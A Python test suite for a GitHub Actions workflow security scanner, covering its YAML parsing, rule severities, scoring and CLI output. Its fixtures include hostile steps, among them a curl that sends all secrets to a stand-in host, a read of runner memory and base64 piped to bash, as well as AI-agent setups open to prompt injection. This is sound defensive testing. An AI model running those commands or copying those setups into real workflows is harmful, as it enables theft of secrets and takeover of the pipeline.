#!/usr/bin/env python3
"""Checks for scanner.py. Run: python3 test_scanner.py

No network and no dependencies. Two optional extras:
  CORPUS=/path/to/checkouts python3 test_scanner.py   also scans every workflow below that folder and, if PyYAML
                                                      is installed, compares the YAML reader with it file by file
"""
import contextlib
import io
import json
import os
import pathlib
import random
import sys
import tempfile

import scanner

HEAD = "on: {TRIG}\npermissions: {PERM}\njobs:\n  j:\n    runs-on: ubuntu-latest\n"
SHA1 = "a" * 40


def wf(steps, trig="push", perm="{}", extra=""):
    """A workflow with one job. `extra` holds more keys of the job, `steps` its steps."""
    return (HEAD.replace("{TRIG}", trig).replace("{PERM}", perm) + extra + "    steps:\n"
            + "".join("      " + line + "\n" for line in steps.strip("\n").split("\n")))


def scan(text, kind="workflow", path=".github/workflows/t.yml", **kw):
    return scanner.scan_text(path, text, kind, **kw)


def found(text, **kw):
    """{rule: worst severity} for a workflow text."""
    out = {}
    for g in scan(text, **kw).findings:
        if g["rule"] not in out or scanner.RANK[g["severity"]] < scanner.RANK[out[g["rule"]]]:
            out[g["rule"]] = g["severity"]
    return out


# ---------- the YAML reader ----------

YAML = [  # (text, value)
    ("a: 1\nb:\n  - x\n  - y: 2\n    z: 3\n", {"a": "1", "b": ["x", {"y": "2", "z": "3"}]}),
    ("a:\n- x\n- y\nb: c\n", {"a": ["x", "y"], "b": "c"}),                      # a list at the indent of its key
    ("on: [push, pull_request]\n", {"on": ["push", "pull_request"]}),
    ("a: {b: 1, c: [2, 3], 'd e': \"f\"}\n", {"a": {"b": "1", "c": ["2", "3"], "d e": "f"}}),
    ("a: |\n  one\n  two\n\nb: >-\n  one\n  two\n\n  three\n", {"a": "one\ntwo\n", "b": "one two\nthree"}),
    ("a: |+\n  x\n\nb: |2\n   y\n", {"a": "x\n\n", "b": " y\n"}),
    ("a: >\n  ${{ x }}\n", {"a": "${{ x }}\n"}),                               # the line break that makes `if:` always true
    ("a: 'it''s'\nb: \"q\\\"\\n\\x41\\u00e9\"\n", {"a": "it's", "b": "q\"\nA\u00e9"}),
    ("a: one\n  two\n  three\nb: x # note\nc: 'x # no note'\nd: a#b\n", {"a": "one two three", "b": "x", "c": "x # no note", "d": "a#b"}),
    ("a: &x {k: v}\nb: *x\nc:\n  <<: *x\n  k2: v2\n", {"a": {"k": "v"}, "b": {"k": "v"}, "c": {"k": "v", "k2": "v2"}}),
    ("steps:\n  - &s\n    run: a\n  - *s\n", {"steps": [{"run": "a"}, {"run": "a"}]}),
    ("a: !!str 1\nb: ~\nc:\nd: \"\"\n", {"a": "1", "b": "~", "c": "", "d": ""}),
    ("---\na: 1\n...\n", {"a": "1"}),
    ("- - a\n  - b\n- c\n", [["a", "b"], "c"]),
    ("a: [\n  x,   # note\n  y\n]\nb: {k: 'v, w', l: [1, {m: n}]}\n", {"a": ["x", "y"], "b": {"k": "v, w", "l": ["1", {"m": "n"}]}}),
    ("\"quoted key\": 1\n'k: 2': 3\nurl: http://x/y:z\n", {"quoted key": "1", "k: 2": "3", "url": "http://x/y:z"}),
    ("if: github.ref == 'refs/heads/main' && !cancelled()\n", {"if": "github.ref == 'refs/heads/main' && !cancelled()"}),
    ("a: \"one\n  two\"\n", {"a": "one two"}),
    ("\ufeffa: 1\r\nb: 2\r\n", {"a": "1", "b": "2"}),
]


def plain(n):
    return {str(k): plain(v) for k, v in n.items()} if isinstance(n, dict) else [plain(v) for v in n] if isinstance(n, list) else str(n)


def test_yaml():
    for text, want in YAML:
        got = plain(scanner.load(text))
        assert got == want, (text, got, want)
    doc = scanner.load("jobs:\n  a:\n    steps:\n      - run: |\n          one\n          ${{ x }}\n")
    step = doc["jobs"]["a"]["steps"][0]
    assert doc.lines["jobs"] == 1 and step["run"].line == 4 and scanner.line_at(step["run"], step["run"].index("$")) == 6
    for bad in ("a:\n\tb: 1\n", "a: [1, 2\n", "a: 'open\n", "a: *nope\n", "? a\n: b\n", "a: 1\n  b: 2\n c: 3\n", "a:\n  b: 1\n  - c: 2\n"):
        try:
            scanner.load(bad)
            raise AssertionError(f"accepted: {bad!r}")
        except scanner.YamlError:
            pass
    f = scan("jobs:\n\tx: 1\n")  # a file that cannot be read is reported, not skipped
    assert [(g["rule"], g["severity"], g["line"]) for g in f.findings] == [("parse-error", "high", 2)] and f.score == 80  # never an A


# ---------- the rules ----------

CASES = [  # (what it shows, workflow, {rule: severity} that must be found, rules that must not be found)
    ("an issue title in a script", wf('- run: echo "${{ github.event.issue.title }}"', "issues"), {"template-injection": "critical"}, []),
    ("the same text through env", wf('- run: echo "$T"\n  env:\n    T: ${{ github.event.issue.title }}', "issues"), {}, ["template-injection"]),
    ("env set to it, then pasted", wf('- run: echo ${{ env.T }}\n  env:\n    T: ${{ github.event.comment.body }}', "issue_comment"),
     {"template-injection": "critical"}, []),
    ("a pull request title, no secrets", wf('- run: echo "${{ github.event.pull_request.title }}"', "pull_request"), {"template-injection": "medium"}, []),
    ("an issue title where no issue exists", wf('- run: echo "${{ github.event.issue.title }}"', "push"), {}, ["template-injection"]),
    ("a context that is only compared", wf("- run: echo ${{ startsWith(github.event.issue.title, 'x') && 'a' || 'b' }}\n"
                                           "- run: echo ${{ github.event.comment.body == 'go' }}", "issues"), {}, ["template-injection"]),
    ("index syntax", wf("- run: echo ${{ github.event['issue']['title'] }}", "issues"), {"template-injection": "critical"}, []),
    ("the whole event as JSON", wf("- run: echo '${{ toJSON(github.event) }}'", "issue_comment"), {"template-injection": "critical"}, []),
    ("a number cannot hold code", wf("- run: echo ${{ github.event.pull_request.number }} ${{ github.sha }}", "pull_request_target"), {}, ["template-injection"]),
    ("an input needs write access", wf("- run: echo ${{ inputs.name }}", "workflow_dispatch"), {"template-injection": "low"}, []),
    ("github-script", wf("- uses: actions/github-script@" + SHA1 + "\n  with:\n    script: console.log('${{ github.head_ref }}')", "pull_request_target"),
     {"template-injection": "critical"}, []),
    ("a matrix made while the workflow runs", wf("- run: echo ${{ matrix.name }}", "workflow_run",
                                                 extra="    strategy:\n      matrix:\n        name: ${{ fromJSON(needs.a.outputs.names) }}\n"),
     {"template-injection": "medium"}, []),
    ("a matrix written in the file", wf("- run: echo ${{ matrix.name }}", "workflow_run", extra="    strategy:\n      matrix:\n        name: [a, b]\n"),
     {}, ["template-injection"]),
    ("steps under parallel", wf('- parallel:\n    - run: echo "${{ github.event.issue.title }}"', "issues"), {"template-injection": "critical"}, []),

    ("pull request code with secrets", wf("- uses: actions/checkout@v4\n  with:\n    ref: ${{ github.event.pull_request.head.sha }}\n- run: npm ci\n"
                                          "  env:\n    T: ${{ secrets.NPM }}", "pull_request_target"), {"pwn-request": "critical", "dangerous-trigger": "low"}, []),
    ("the same with nothing to steal", wf("- uses: actions/checkout@v4\n  with:\n    ref: ${{ github.event.pull_request.head.sha }}\n- run: npm ci",
                                          "pull_request_target"), {"pwn-request": "medium"}, []),
    ("checkout v7 refuses it", wf("- uses: actions/checkout@v7\n  with:\n    ref: ${{ github.event.pull_request.head.sha }}\n- run: npm ci",
                                  "pull_request_target", "write-all"), {}, ["pwn-request"]),
    ("v7 with the switch", wf("- uses: actions/checkout@v7\n  with:\n    ref: ${{ github.event.pull_request.head.sha }}\n    allow-unsafe-pr-checkout: true\n"
                              "- run: make", "pull_request_target", "write-all"), {"pwn-request": "critical"}, []),
    ("a fork guard", wf("- uses: actions/checkout@v4\n  with:\n    ref: ${{ github.event.pull_request.head.sha }}\n- run: make", "pull_request_target",
                        "write-all", "    if: github.event.pull_request.head.repo.full_name == github.repository\n"), {}, ["pwn-request"]),
    ("approval, then a commit", wf("- uses: actions/checkout@v4\n  with:\n    ref: ${{ github.event.pull_request.head.sha }}\n- run: make",
                                   "pull_request_target", "write-all", "    environment: ci\n"), {"pwn-request": "high"}, []),
    ("approval, then a branch", wf("- uses: actions/checkout@v4\n  with:\n    ref: ${{ github.event.pull_request.head.ref }}\n"
                                   "    repository: ${{ github.event.pull_request.head.repo.full_name }}\n- run: make",
                                   "pull_request_target", "write-all", "    environment: ci\n"), {"pwn-request": "critical"}, []),
    ("gh pr checkout on a comment", wf("- run: gh pr checkout ${{ github.event.issue.number }}\n- run: ./build.sh", "issue_comment", "write-all"),
     {"pwn-request": "critical"}, []),
    ("a fetch that is not checked out", wf("- uses: actions/checkout@v4\n- run: |\n    git fetch origin pull/${{ github.event.pull_request.number }}/head:pr\n"
                                           "    node scripts/diff.js", "pull_request_target", "write-all"), {}, ["pwn-request"]),
    ("a fetch that is", wf("- run: |\n    git fetch origin \"$HEAD_SHA\"\n    git checkout FETCH_HEAD\n    make test", "workflow_run", "write-all"),
     {"pwn-request": "critical"}, []),
    ("the default checkout is the base", wf("- uses: actions/checkout@v4\n- run: make", "pull_request_target", "write-all"), {}, ["pwn-request"]),
    ("the switch on a manual run", wf("- uses: actions/checkout@v7\n  with:\n    ref: ${{ inputs.sha }}\n    allow-unsafe-pr-checkout: true",
                                      "workflow_dispatch"), {"pwn-request": "low"}, []),

    ("an agent anyone can start", wf("- uses: anthropics/claude-code-action@" + SHA1 + "\n  with:\n    allowed_non_write_users: '*'\n"
                                     "    anthropic_api_key: ${{ secrets.KEY }}", "issues", "{issues: write}"),
     {"ai-agent-open-access": "high", "ai-prompt-injection": "high"}, []),
    ("the same action with its defaults", wf("- uses: anthropics/claude-code-action@" + SHA1 + "\n  with:\n    anthropic_api_key: ${{ secrets.KEY }}",
                                             "issue_comment", "{issues: write}"), {}, ["ai-agent-open-access", "ai-prompt-injection"]),
    ("an issue body in a prompt", wf("- uses: google-github-actions/run-gemini-cli@" + SHA1 + "\n  with:\n    prompt: |\n      Triage this:\n"
                                     "      ${{ github.event.issue.body }}\n    gemini_api_key: ${{ secrets.KEY }}", "issues", "{issues: write}"),
     {"ai-prompt-injection": "high"}, []),
    ("that, with the sandbox off", wf("- uses: openai/codex-action@" + SHA1 + "\n  with:\n    prompt: ${{ github.event.issue.body }}\n    allow-users: '*'\n"
                                      "    sandbox: danger-full-access\n    openai-api-key: ${{ secrets.KEY }}", "issues", "{issues: write}"),
     {"ai-prompt-injection": "critical", "ai-agent-open-access": "high"}, []),
    ("a CLI agent without prompts", wf("- run: claude -p \"fix it\" --dangerously-skip-permissions", "issue_comment"), {"ai-agent-open-access": "high"}, []),
    ("inference without tools", wf("- uses: actions/ai-inference@" + SHA1 + "\n  with:\n    prompt: ${{ github.event.issue.body }}", "issues"),
     {}, ["ai-prompt-injection"]),

    ("no permissions block", "on: push\njobs:\n  j:\n    runs-on: x\n    steps:\n      - run: make\n", {"excessive-permissions": "low"}, []),
    ("the same on a comment", "on: issue_comment\njobs:\n  j:\n    runs-on: x\n    steps:\n      - run: make\n", {"excessive-permissions": "medium"}, []),
    ("write-all", wf("- run: make", perm="write-all"), {"excessive-permissions": "medium"}, []),
    ("a minimal block", wf("- run: make", perm="{contents: read}"), {}, ["excessive-permissions"]),
    ("secrets: inherit", "on: push\npermissions: {}\njobs:\n  j:\n    uses: other/repo/.github/workflows/w.yml@v1\n    secrets: inherit\n",
     {"secrets-inherit": "medium", "unpinned-workflow": "high"}, []),
    ("the same, pinned and local", "on: push\npermissions: {}\njobs:\n  j:\n    uses: ./.github/workflows/w.yml\n    secrets: inherit\n",
     {"secrets-inherit": "low"}, ["unpinned-workflow"]),
    ("the SLSA builder needs a tag", "on: push\npermissions: {}\njobs:\n  j:\n    uses: slsa-framework/slsa-github-generator/.github/workflows/"
     "generator_generic_slsa3.yml@v2.1.0\n", {"unpinned-workflow": "low"}, []),
    ("every secret as JSON", wf("- run: ./deploy\n  env:\n    ALL: ${{ toJSON(secrets) }}"), {"all-secrets-exposed": "high"}, ["secret-stealer"]),
    ("a secret by computed name", wf("- run: ./deploy\n  env:\n    K: ${{ secrets[format('KEY_{0}', matrix.env)] }}"), {"all-secrets-exposed": "medium"}, []),
    ("a secret by name", wf("- run: ./deploy\n  env:\n    K: ${{ secrets.KEY }}\n- run: kubectl get secrets [--all]"), {}, ["all-secrets-exposed"]),
    ("an app token with everything", wf("- uses: actions/create-github-app-token@" + SHA1 + "\n  with:\n    app-id: 1\n    private-key: ${{ secrets.K }}"),
     {"unscoped-app-token": "medium"}, []),
    ("an app token with a scope", wf("- uses: actions/create-github-app-token@" + SHA1 + "\n  with:\n    app-id: 1\n    permission-contents: read"),
     {}, ["unscoped-app-token"]),

    ("every secret sent away", wf("- run: curl -d \"$S\" https://example.invalid/x\n  env:\n    S: ${{ toJSON(secrets) }}"), {"secret-stealer": "critical"}, []),
    ("the runner's memory", wf("- run: sudo cat /proc/$(pgrep -f Runner.Worker)/mem | strings"), {"secret-stealer": "critical"}, []),
    ("decode and run", wf("- run: echo aWQK | base64 -d | bash"), {"secret-stealer": "high"}, []),
    ("a comment that names the runner", wf("- run: |\n    # see src/Runner.Worker/JobExtension.cs\n    cat /proc/meminfo"), {}, ["secret-stealer"]),

    ("a third-party tag with a token", wf("- uses: some/action@v1", perm="{contents: write}"), {"unpinned-action": "medium"}, []),
    ("the same with nothing to take", wf("- uses: some/action@v1"), {"unpinned-action": "low"}, []),
    ("a hash", wf("- uses: some/action@" + SHA1 + " # v1.2.3", perm="{contents: write}"), {}, ["unpinned-action"]),
    ("GitHub's own action by tag", wf("- uses: actions/checkout@v7", perm="{contents: write}"), {"unpinned-action": "low"}, []),
    ("a local action", wf("- uses: ./.github/actions/x"), {}, ["unpinned-action"]),
    ("an image without a digest", wf("- uses: docker://alpine:3.20", extra="    container: node\n"), {"unpinned-image": "medium"}, []),
    ("an image with one", wf("- uses: docker://alpine:3.20@sha256:" + "b" * 64), {}, ["unpinned-image"]),
    ("an image named by the matrix", wf("- run: make", extra="    strategy:\n      matrix:\n        img: ['node:22', 'node']\n    container: ${{ matrix.img }}\n"),
     {"unpinned-image": "medium"}, []),
    ("a script piped to a shell", wf("- run: curl -sSL https://example.invalid/install.sh | sudo bash"), {"unverified-script": "medium"}, []),
    ("a download that is checked", wf("- run: |\n    curl -sSLo i.sh https://example.invalid/i.sh\n    echo \"abc  i.sh\" | sha256sum -c\n    bash i.sh"),
     {}, ["unverified-script"]),

    ("a bot check that can be passed", wf("- run: gh pr merge --auto", "pull_request_target", "write-all", "    if: github.actor == 'dependabot[bot]'\n"),
     {"spoofable-bot-check": "high"}, []),
    ("a check of the author", wf("- run: gh pr merge", "pull_request_target", extra="    if: github.event.pull_request.user.login == 'dependabot[bot]'\n"),
     {}, ["spoofable-bot-check"]),
    ("a condition that is always true", wf("- run: make\n  if: ${{ github.ref == 'refs/heads/main' }} && success()"), {"always-true-condition": "medium"}, []),
    ("a folded condition with a line break", wf("- run: make\n  if: >\n    ${{ github.ref == 'refs/heads/main' }}"), {"always-true-condition": "medium"}, []),
    ("the same, stripped", wf("- run: make\n  if: >-\n    ${{ github.ref == 'refs/heads/main' }}\n- run: make\n  if: github.ref == 'x'"),
     {}, ["always-true-condition"]),
    ("contains on a string", wf("- run: make\n  if: contains('refs/heads/main refs/heads/dev', github.ref)"), {"unsound-contains": "low"}, []),
    ("a fork's code on your own machine", "on: pull_request\npermissions: {}\njobs:\n  j:\n    runs-on: [self-hosted, linux]\n    steps:\n      - run: make\n",
     {"self-hosted-runner": "high"}, []),
    ("your own machine on push", "on: push\npermissions: {}\njobs:\n  j:\n    runs-on: self-hosted\n    steps:\n      - run: make\n", {}, ["self-hosted-runner"]),

    ("a cache before a release", wf("- uses: actions/cache@" + SHA1 + "\n- run: npm publish", "{release: {types: [published]}}"), {"cache-poisoning": "medium"}, []),
    ("a cache in a test run", wf("- uses: actions/cache@" + SHA1 + "\n- run: npm test"), {}, ["cache-poisoning"]),
    ("an artifact from the run that started this", wf("- uses: actions/download-artifact@" + SHA1 + "\n  with:\n    run-id: ${{ github.event.workflow_run.id }}",
                                                      "workflow_run"), {"artifact-poisoning": "medium"}, []),
    ("an outsider's text into GITHUB_ENV", wf("- run: |\n    m=$(echo \"$T\" | tr a b)\n    echo \"MSG=$m\" >> $GITHUB_ENV\n  env:\n"
                                              "    T: ${{ github.event.pull_request.title }}", "pull_request_target"), {"github-env-write": "high"}, []),
    ("a fixed value into GITHUB_ENV", wf("- run: echo \"A=1\" >> \"$GITHUB_ENV\"\n  env:\n    T: ${{ github.event.pull_request.title }}", "pull_request_target"),
     {}, ["github-env-write"]),
    ("a token left in an old checkout", wf("- uses: actions/checkout@v4", perm="{contents: write}"), {"credential-persistence": "low"}, []),
    ("the whole checkout as an artifact", wf("- uses: actions/checkout@v4\n- uses: actions/upload-artifact@" + SHA1 + "\n  with:\n    path: .",
                                             perm="{contents: write}"), {"credential-persistence": "high"}, []),
    ("checkout v6 keeps it elsewhere", wf("- uses: actions/checkout@v6\n- uses: actions/checkout@v4\n  with:\n    persist-credentials: false",
                                          perm="{contents: write}"), {}, ["credential-persistence"]),
    ("old workflow commands", wf("- run: echo \"::set-env name=A::b\"\n- run: make\n  env:\n    ACTIONS_ALLOW_UNSECURE_COMMANDS: true"),
     {"insecure-commands": "high"}, []),
    ("debug logging", "on: push\npermissions: {}\nenv:\n  ACTIONS_STEP_DEBUG: true\njobs:\n  j:\n    runs-on: x\n    steps:\n      - run: make\n",
     {"debug-enabled": "low"}, []),
    ("a stored token where OIDC exists", wf("- run: npm publish\n  env:\n    NODE_AUTH_TOKEN: ${{ secrets.NPM_TOKEN }}"), {"long-lived-publish-token": "low"}, []),
    ("a registry password in the file", "on: push\npermissions: {}\njobs:\n  j:\n    runs-on: x\n    container:\n      image: a@sha256:" + "c" * 64
     + "\n      credentials:\n        username: u\n        password: hunter2\n    steps:\n      - run: make\n", {"hardcoded-credentials": "high"}, []),
    ("hidden characters", wf("- run: echo ok \u202e# gnp.exe"), {"hidden-unicode": "high"}, []),
]


def test_rules():
    for what, text, want, never in CASES:
        got = found(text)
        for rule, sev in want.items():
            assert got.get(rule) == sev, f"{what}: {rule} should be {sev}, got {got.get(rule)}\n{text}\n{got}"
        for rule in never:
            assert rule not in got, f"{what}: {rule} must not be reported ({got[rule]})\n{text}"
        assert "parse-error" not in got, what
    assert set(scanner.RULES) >= {g for _, t, w, n in CASES for g in list(w) + n}
    for rule in scanner.RULES:  # every rule explains itself
        assert all(len(part) > 20 for part in scanner.RULES[rule]), rule


def test_credentials():
    # token-shaped text is put together here, so that no secret scanner mistakes this file for a leak
    for label, value in (("GitHub token", "gh" + "p_" + "A1b2C3d4" * 5), ("AWS access key", "AK" + "IA" + "ABCDEFGHIJKLMNOP"),
                         ("npm token", "np" + "m_" + "a1B2" * 9), ("private key", "-----BEGIN " + "RSA PRIVATE KEY-----")):
        f = scan(wf(f"- run: deploy --token {value}"))
        hit = [g for g in f.findings if g["rule"] == "hardcoded-credentials"]
        assert hit and label in hit[0]["message"] and value not in hit[0]["message"], (label, f.findings)
    assert "hardcoded-credentials" not in found(wf("- run: deploy --token ${{ secrets.TOKEN }}"))


def test_actions():
    action = ("name: a\ninputs:\n  cmd: {description: c}\nruns:\n  using: composite\n  steps:\n    - run: echo ${{ inputs.cmd }}\n      shell: bash\n"
              "    - uses: some/dep@v1\n")
    assert found(action, kind="action", path="action.yml") == {"action-input-injection": "medium", "unpinned-action": "low"}
    assert found(action, kind="action", path=".github/actions/x/action.yml")["action-input-injection"] == "low"  # its callers are this repository
    assert found("runs:\n  using: composite\n  steps:\n    - run: echo \"$CMD\"\n      shell: bash\n      env:\n        CMD: ${{ inputs.cmd }}\n", kind="action") == {}
    assert found("runs:\n  using: node16\n  main: i.js\n", kind="action") == {"deprecated-runtime": "medium"}
    assert found("runs:\n  using: node24\n  main: i.js\n", kind="action") == {}
    assert found("runs:\n  using: docker\n  image: docker://alpine\n", kind="action") == {"unpinned-image": "medium"}
    assert scan("name: not a workflow\nversion: 2\n").kind == "skipped"


def test_advisories():
    assert scanner.ADVISORIES and scanner.ADVISORIES_DATE, "run advisories.py to embed the snapshot"
    a = scanner.affected
    assert a((0, 28, 0), "< 0.35.0", "0.35.0") and not a((0, 35, 0), "< 0.35.0", "0.35.0")
    assert a((45, 0, 7), "<= 45.0.7", "46.0.1") and a((45, None, None), "<= 45.0.7", "46.0.1") and not a((46, None, None), "<= 45.0.7", "46.0.1")
    assert a((1, None, None), "= 1", "") and not a((2, 0, 0), "= 1", "")
    assert a((0, 32, 0), ">= 0.31.0, < 0.34.0", "0.34.0") and not a((0, 30, 0), ">= 0.31.0, < 0.34.0", "0.34.0")
    assert not a((1, 0, 0), "something else", "")
    assert scanner.version("v4") == (4, None, None) and scanner.version("1.2.3") == (1, 2, 3) and scanner.version("main") is None
    assert scanner.version(SHA1, " v2.1.0") == (2, 1, 0) and scanner.version(SHA1, " pinned") is None
    saved = scanner.ADVISORIES[:]
    scanner.ADVISORIES[:] = [("bad/action", "< 2.0.0", "2.0.0", "GHSA-test-test-test", "critical", "Example advisory")]
    try:
        assert found(wf("- uses: bad/action@v1.9.0"))["known-vulnerable-action"] == "critical"
        assert found(wf("- uses: Bad/Action@" + SHA1 + " # v1.2.0"))["known-vulnerable-action"] == "critical"  # the version comes from the comment
        assert found(wf("- uses: bad/action@v1"))["known-vulnerable-action"] == "critical"                     # v1 is the newest 1.x: still below 2.0.0
        for ok in ("- uses: bad/action@v2.0.0", "- uses: bad/action@v2", "- uses: bad/action@" + SHA1, "- uses: bad/other@v1"):
            assert "known-vulnerable-action" not in found(wf(ok)), ok
    finally:
        scanner.ADVISORIES[:] = saved


def test_lockfile():
    lock = ("version: 'v0.0.3'\nworkflows:\n    '.github/workflows/ci.yml':\n        - 'some/action@v1'\ndependencies:\n    'some/action@v1':\n"
            "        ref: 'v1'\n        commit: 'sha1-" + SHA1 + "'\n")
    files = {".github/workflows/actions.lock": lock, ".github/workflows/ci.yml": wf("- uses: Some/Action/sub@v1\n- uses: other/thing@v2", perm="{contents: write}"),
             ".github/workflows/other.yml": wf("- uses: some/action@v1")}
    by = {f.path: {g["rule"]: g["severity"] for g in f.findings} for f in scanner.scan_tree(files, lambda p: p)}
    assert by[".github/workflows/ci.yml"] == {"unpinned-action": "medium", "lockfile-gap": "medium"}, by   # the locked tag is fine, the other is not
    assert by[".github/workflows/other.yml"] == {"lockfile-gap": "low", "unpinned-action": "low"}, by       # this workflow is not in the lockfile
    assert by[".github/workflows/actions.lock"] == {}
    bad = scanner.scan_text("actions.lock", lock.replace("sha1-" + SHA1, "v1"), "lock")
    assert [g["rule"] for g in bad.findings] == ["lockfile-gap"] and bad.findings[0]["severity"] == "high"


def test_score_and_ignore():
    assert [scanner.grade(n) for n in (100, 90, 89, 75, 74, 50, 49, 25, 24, 0)] == list("AABBCCDDFF")
    f = scan(wf("\n".join(f"- uses: some/action{i}@v1" for i in range(8)), perm="{contents: write}"))
    assert len(f.findings) == 8 and f.score == 100 - 3 * scanner.WEIGHTS["medium"]          # one rule costs points three times at most
    f = scan(wf('- run: echo "${{ github.event.issue.title }}"', "issues"))
    assert f.score == 100 - scanner.WEIGHTS["critical"] and scanner.grade(f.score) == "F"   # one critical finding is an F
    assert scan(wf("- run: make")).score == 100
    text = wf('- run: echo "${{ github.event.issue.title }}"  # actions-audit: ignore[template-injection] title is checked above\n'
              '# actions-audit: ignore[other-rule]\n- run: echo "${{ github.event.issue.body }}"\n'
              '# actions-audit: ignore\n- run: echo "${{ github.event.issue.body }}"', "issues")
    f = scan(text)
    assert [g["line"] for g in f.findings if g["rule"] == "template-injection"] == [9] and f.ignored == 2, f.findings


# ---------- GitHub lookups, with a pretend GitHub ----------

def pretend(routes):
    def http(url):
        for key, (status, body) in routes.items():
            if url.endswith(key):
                return status, body if isinstance(body, str) else json.dumps(body)
        return 404, ""
    scanner.http, scanner._CACHE = http, {}
    scanner.NET.update(calls=0, down="")


def test_online():
    real_http = scanner.http
    good, fork = "1" * 40, "2" * 40
    repo = lambda name, **kw: (200, dict({"full_name": name, "default_branch": "main", "archived": False, "owner": {"login": name.split("/")[0]},
                                          "pushed_at": "2026-11-01T00:00:00Z"}, **kw))
    try:
        pretend({"/repos/ok/action": repo("ok/action"), "/repos/ok/action/tags?per_page=100": (200, [{"name": "v2.0.0", "commit": {"sha": good}}]),
                 "/repos/old/name": repo("new/name"), "/repos/new/name/tags?per_page=100": (200, []), "/repos/new/name/releases/tags/v1": (404, ""),
                 "/repos/dead/action": repo("dead/action", archived=True), "/repos/dead/action/releases/tags/v1": (200, {"immutable": True}),
                 f"/repos/ok/action/compare/main...{fork}": (404, ""), f"/repos/ok/action/commits/{fork}/branches-where-head": (200, [])})
        f = scan(wf(f"- uses: ok/action@{good} # v2.0.0\n- uses: ok/action@{good} # v1.4.0\n- uses: ok/action@{fork} # v2.0.0\n"
                    "- uses: gone/action@v1\n- uses: old/name@v1\n- uses: dead/action@v1", perm="{contents: write}"))
        scanner.look_up([f])
        by = {(g["rule"], g["line"]): g["severity"] for g in f.findings}
        assert by == {("version-mismatch", 8): "medium", ("impostor-commit", 9): "high", ("missing-action", 10): "high", ("unpinned-action", 10): "medium",
                      ("renamed-action", 11): "medium", ("unpinned-action", 11): "medium", ("archived-action", 12): "medium",
                      ("unpinned-action", 12): "low"}, by      # line 12: the release is immutable, so the tag cannot move

        action = "name: a\nruns:\n  using: composite\n  steps:\n    - uses: dep/inner@v1\n    - run: echo ${{ inputs.x }}\n      shell: bash\n"
        tree = {"tree": [{"type": "blob", "path": p, "size": 10} for p in ("action.yml", ".github/workflows/ci.yml", "README.md")]}
        pretend({"/repos/pub/act": repo("pub/act"), "/repos/pub/act/releases/latest": (200, {"tag_name": "v3.1.0"}),
                 "/repos/pub/act/commits/v3.1.0": (200, {"sha": good, "commit": {"committer": {"date": "2026-10-01T00:00:00Z"}}}),
                 f"/repos/pub/act/git/trees/{good}?recursive=1": (200, tree), f"/pub/act/{good}/action.yml": (200, action),
                 f"/pub/act/{good}/.github/workflows/ci.yml": (200, wf('- run: echo "${{ github.event.issue.title }}"', "issues")),
                 "/repos/pub/act/tags?per_page=100": (200, [{"name": "v3.1.0", "commit": {"sha": good}}, {"name": "v3", "commit": {"sha": good}}]),
                 "/repos/pub/act/releases/tags/v3.1.0": (200, {"immutable": True}),
                 "/dep/inner/v1/action.yml": (200, "runs:\n  using: node16\n  main: i.js\n"), "/repos/dep/inner": repo("dep/inner"),
                 "/repos/dep/inner/releases/tags/v1": (404, "")})
        files, facts = scanner.evaluate_action("pub/act")
        rep = scanner.summarise(files, "pub/act", "medium", 0, facts)
        a = rep["action"]
        assert a["pin"] == f"uses: pub/act@{good}  # v3.1.0" and a["immutable_release"] and a["tag"] == "v3.1.0" and a["uses"] == 1, a
        assert a["parts"] == {"runs": 94, "published": 100, "publisher": 20} and rep["summary"]["score"] == 20, a   # the publisher's workflow is the way in
        assert {f["path"]: f["part"] for f in rep["files"]} == {"pub/act/action.yml": "runs", "dep/inner@v1 (used by the action)": "runs",
                                                                 "pub/act/.github/workflows/ci.yml": "publisher", "pub/act (the repository)": "published"}

        pretend({})  # GitHub is away: the scan still finishes and says so
        scanner.NET["down"] = "GitHub cannot be reached"
        f = scan(wf("- uses: some/action@v1"))
        scanner.look_up([f])
        assert scanner.summarise([f], "x", "medium", 0)["summary"]["online_stopped"]
    finally:
        scanner.http, scanner._CACHE = real_http, {}
        scanner.NET.update(calls=0, down="")


# ---------- the command line ----------

def run(*argv):
    out = io.StringIO()
    with contextlib.redirect_stdout(out):
        code = scanner.main(list(argv))
    return code, out.getvalue()


def test_cli():
    with tempfile.TemporaryDirectory() as tmp:
        root = pathlib.Path(tmp)
        (root / ".github/workflows").mkdir(parents=True)
        (root / "node_modules/x/.github/workflows").mkdir(parents=True)
        (root / ".github/workflows/bad.yml").write_text(wf('- run: echo "${{ github.event.issue.title }}"\n- uses: some/action@v1', "issues"))
        (root / ".github/workflows/good.yml").write_text(wf("- run: make"))
        (root / ".github/workflows/notes.txt").write_text("not yaml")
        (root / "node_modules/x/.github/workflows/dep.yml").write_text(wf("- run: curl https://example.invalid | sh"))
        (root / "action.yml").write_text("runs:\n  using: node24\n  main: i.js\n")
        code, text = run("local", tmp)
        assert code == 1 and "bad.yml   19/100 F" in text and "template-injection" in text and "3 file(s), 2 finding(s): 1 critical, 1 low." in text, text
        assert "dep.yml" not in text and "Score 19/100, grade F" in text
        code, text = run("local", tmp, "--format", "json")
        rep = json.loads(text)
        assert code == 1 and rep["summary"]["score"] == 19 and rep["summary"]["failed"] and [f["score"] for f in rep["files"]].count(100) == 2
        assert rep["rules"]["template-injection"]["fix"] and rep["files"][0]["findings"][0]["line"] == 7
        code, text = run("local", tmp, "--format", "sarif")
        run0 = json.loads(text)["runs"][0]
        assert json.loads(text)["version"] == "2.1.0" and {r["ruleId"] for r in run0["results"]} == {"template-injection", "unpinned-action"}
        assert run0["results"][0]["locations"][0]["physicalLocation"]["region"]["startLine"] >= 1 and run0["tool"]["driver"]["rules"][0]["properties"]["security-severity"]
        assert run("local", str(root / ".github/workflows/good.yml"))[0] == 0
        assert run("local", str(root / ".github/workflows/good.yml"), "--min-score", "100")[0] == 0
        assert run("local", tmp, "--fail-on", "critical")[0] == 1
        (root / ".github/workflows/bad.yml").write_text(wf("- uses: some/action@v1"))
        assert run("local", tmp, "--fail-on", "medium")[0] == 0 and run("local", tmp, "--fail-on", "low")[0] == 1 and run("local", tmp, "--min-score", "100")[0] == 1
        report = root / "out.json"
        with contextlib.redirect_stderr(io.StringIO()):
            assert run("local", tmp, "--format", "json", "--output", str(report))[1] == "" and json.loads(report.read_text())["summary"]["files"] == 3
    with tempfile.TemporaryDirectory() as empty:
        code, text = run("local", empty)
        assert code == 0 and "No workflows or action files found" in text and "grade" not in text, text
    hostile = wf("- run: make\n  name: \"\\e[2J::error::spoofed\"")  # file content must not draw on the terminal or the CI log
    rep = scanner.summarise([scan(hostile + "- uses: some/action@v1 # \x1b[31m\n")], "t", "medium", 0)
    out = io.StringIO()
